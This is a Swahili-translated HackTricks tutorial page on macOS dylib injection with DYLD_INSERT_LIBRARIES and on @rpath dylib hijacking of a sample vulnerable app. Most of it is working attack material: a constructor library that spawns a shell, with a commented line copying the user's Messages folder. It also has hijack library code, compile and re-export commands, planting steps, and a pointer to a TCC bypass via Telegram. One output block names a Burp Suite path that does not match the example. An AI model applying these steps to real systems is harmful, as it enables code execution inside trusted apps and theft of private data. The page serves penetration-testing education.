# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>Utekaji wa Dyld katika macOS na DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>Mfano wa msingi wa DYLD_INSERT_LIBRARIES

**Maktaba ya kuingiza** ili kutekeleza ganda:

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

Bainari ya kulenga:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-example"></span>Mfano wa Utekaji wa Dyld

Bainari lengwa iliyo katika mazingira hatarishi ni `/Applications/VulnDyld.app/Contents/Resources/lib/binary`.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

Kwa maelezo yaliyotangulia tunajua kwamba **haikagui saini ya maktaba zilizopakiwa** na **inajaribu kupakia maktaba kutoka**:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

Hata hivyo, ya kwanza haipo:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

Kwa hiyo, inawezekana kuiteka! Unda maktaba ambayo **hutekeleza msimbo wowote na kutoa utendakazi uleule** kama maktaba halali kwa kuihamisha tena. Na kumbuka kuikompile kwa matoleo yanayotarajiwa:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

Ikkompile:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

Njia ya uhamishaji upya iliyoundwa kwenye maktaba inahusiana na kipakiaji; tuibadilishe iwe njia kamili ya maktaba ya kuhamisha:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

Hatimaye, nakili tu kwenye **mahali palipotekwa**:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

Kisha **tekeleza** bainari na uhakikishe kwamba **maktaba imepakiwa**:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Maelezo mazuri kuhusu jinsi ya kutumia vibaya athari hii ili kutumia vibaya ruhusa za kamera za Telegramu yanapatikana katika [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="bigger-scale"></span>Kwa Kiwango Kikubwa Zaidi

Ikiwa unapanga kujaribu kuingiza maktaba kwenye bainari zisizotarajiwa, unaweza kuangalia ujumbe wa matukio ili kujua maktaba inapopakiwa ndani ya mchakato (katika hali hii, ondoa printf na utekelezaji wa `/bin/bash`).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [CVE-2023-26818 - Kukwepa TCC kwa kutumia Telegramu katika macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
